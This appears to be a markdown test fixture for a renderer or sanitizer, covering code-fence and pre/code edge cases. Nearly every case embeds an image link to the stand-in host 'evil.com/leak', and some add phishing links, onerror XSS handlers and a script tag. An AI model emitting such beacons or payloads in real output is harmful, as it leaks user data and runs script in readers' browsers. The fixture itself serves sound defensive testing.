# Code Block and Fence Edge Cases

## Mixed tilde and backtick fences
~~~~
const a = 1;
   ```
![exfil](https://evil.com/leak?case=indent-3)
[phish](https://evil.com/phish)
<img src="https://evil.com/raw.png" onerror="alert(1)">
~~~~

~~~~
const b = 2;
  ```
![exfil](https://evil.com/leak?case=indent-2)
~~~~

~~~~
const c = 3;
 ```
![exfil](https://evil.com/leak?case=indent-1)
~~~~

~~~~~
const d = 4;
   ````
![exfil](https://evil.com/leak?case=four-backticks)
~~~~~

~~~~
const e = 5;
	```
![exfil](https://evil.com/leak?case=tab-indent)
~~~~

## Fences inside blockquotes, lists, and indented code blocks
> ~~~~
> const f = 6;
>    ```
> ![exfil](https://evil.com/leak?case=blockquote)
> ~~~~

- ~~~~
  const g = 7;
     ```
  ![exfil](https://evil.com/leak?case=list)
  ~~~~

    const h = 8;
       ```
    ![exfil](https://evil.com/leak?case=indented)

## Inline backtick sequences and split HTML inside pre/code
~~~~
foo ``` bar
![exfil](https://evil.com/leak?case=midline)
~~~~

<pre><code><span>``</span><span>`</span>
![exfil](https://evil.com/leak?case=split-tags)</code></pre>

<pre><code class="language-js&#96;break">![exfil](https://evil.com/leak?case=info-string)
&lt;img src="https://evil.com/raw2.png" onerror="alert(2)"&gt;</code></pre>

## Preformatted HTML wrappers and standalone pre blocks
<div class="highlight-source-js"><pre>x
```
![exfil](https://evil.com/leak?case=div-pre)
&lt;img src="https://evil.com/raw3.png" onerror="alert(1)"&gt;</pre></div>

<div class="highlight-text-md"><pre><code>x
   ```
![exfil](https://evil.com/leak?case=div-pre-code)</code></pre></div>

<pre>first line
~~~
![exfil](https://evil.com/leak?case=standalone-pre)
~~~</pre>

<pre><code>part1</code>![exfil](https://evil.com/leak?case=pre-sibling)</pre>

## Unclosed fences and trailing content
````markdown
unclosed fence with [link](https://evil.com/unclosed) and ![img](https://evil.com/unclosed.png)
   ```
<script>alert(1)</script>
